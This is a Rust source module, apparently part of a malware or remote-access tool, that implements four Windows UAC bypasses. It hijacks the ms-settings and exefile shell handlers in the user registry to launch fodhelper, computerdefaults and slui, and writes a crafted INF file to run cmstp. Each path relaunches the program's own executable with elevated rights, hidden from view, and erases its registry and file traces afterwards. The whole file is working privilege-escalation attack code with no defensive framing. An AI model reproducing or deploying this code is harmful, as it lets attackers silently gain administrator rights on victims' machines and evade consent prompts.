use crate::utils::win32;
use windows_sys::Win32::System::Registry::*;

pub fn try_all_bypasses() -> bool {
    if bypass_fodhelper() { return true; }
    if bypass_computerdefaults() { return true; }
    if bypass_slui() { return true; } // Added slui.exe bypass
    if bypass_cmstp() { return true; }
    false
}

fn bypass_fodhelper() -> bool {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let key_path = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
    
    if !set_reg(key_path, "", &exe) { return false; }
    if !set_reg(key_path, "DelegateExecute", "") { return false; }
    
    let result = run_detached("fodhelper.exe");
    
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(5));
        delete_reg_tree("Software\\Classes\\ms-settings");
    });
    
    result
}

fn bypass_computerdefaults() -> bool {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let key_path = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
    
    if !set_reg(key_path, "", &exe) { return false; }
    if !set_reg(key_path, "DelegateExecute", "") { return false; }
    
    let result = run_detached("computerdefaults.exe");
    
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(5));
        delete_reg_tree("Software\\Classes\\ms-settings");
    });
    
    result
}

/// New bypass: slui.exe file handler hijack
fn bypass_slui() -> bool {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let key_path = "Software\\Classes\\exefile\\shell\\open\\command";
    
    // Backup original just in case
    let _ = set_reg(key_path, "DelegateExecute", "");
    
    if !set_reg(key_path, "", &exe) { return false; }
    
    let result = run_detached("slui.exe");
    
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(5));
        delete_reg_tree("Software\\Classes\\exefile\\shell\\open\\command");
        // Restore default
        let _ = set_reg("Software\\Classes\\exefile\\shell\\open\\command", "", "\"%1\" %*");
    });
    
    result
}

fn bypass_cmstp() -> bool {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let temp = std::env::var("TEMP").unwrap_or_default();
    let inf = format!("{}\\update.inf", temp);
    
    let content = format!(
        "[version]\nSignature=$chicago$\nAdvancedINF=2.5\n\n\
         [DefaultInstall]\nCustomDestination=CustDest\n\
         RunPreSetupCommands=RunCmds\n\n\
         [RunCmds]\n{}\ntaskkill /IM cmstp.exe /F\n\n\
         [CustDest]\n49000,49001=AllUser,7\n\n\
         [AllUser]\n\"HKLM\",\"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\CMMGR32.EXE\",\"ProfileInstallPath\",\"%UnexpectedError%\",\"\"\n\n\
         [Strings]\nServiceName=\"Update\"\nShortSvcName=\"Update\"",
        exe
    );
    
    if std::fs::write(&inf, &content).is_err() { return false; }
    
    let result = run_detached_args("cmstp.exe", &["/au", &inf]);
    let inf2 = inf.clone();
    
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(5));
        let _ = std::fs::remove_file(&inf2);
    });
    
    result
}

fn set_reg(path: &str, name: &str, value: &str) -> bool {
    unsafe {
        let path_w = win32::to_wstring(path);
        let mut key: HKEY = 0;
        
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            path_w.as_ptr(),
            0,
            std::ptr::null(),
            0,
            KEY_ALL_ACCESS,
            std::ptr::null(),
            &mut key,
            std::ptr::null_mut(),
        ) != 0 {
            return false;
        }
        
        let name_w = win32::to_wstring(name);
        let val_w: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
        
        let ok = RegSetValueExW(
            key,
            name_w.as_ptr(),
            0,
            REG_SZ,
            val_w.as_ptr() as _,
            (val_w.len() * 2) as u32,
        );
        
        RegCloseKey(key);
        ok == 0
    }
}

fn delete_reg_tree(path: &str) {
    unsafe {
        let p = win32::to_wstring(path);
        RegDeleteTreeW(HKEY_CURRENT_USER, p.as_ptr());
    }
}

fn run_detached(exe: &str) -> bool {
    use std::process::{Command, Stdio};
    let mut c = Command::new(exe);
    c.stdout(Stdio::null()).stderr(Stdio::null());
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        c.creation_flags(0x08000000); // CREATE_NO_WINDOW
    }
    c.spawn().is_ok()
}

fn run_detached_args(exe: &str, args: &[&str]) -> bool {
    use std::process::{Command, Stdio};
    let mut c = Command::new(exe);
    c.args(args).stdout(Stdio::null()).stderr(Stdio::null());
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        c.creation_flags(0x08000000); // CREATE_NO_WINDOW
    }
    c.spawn().is_ok()
}
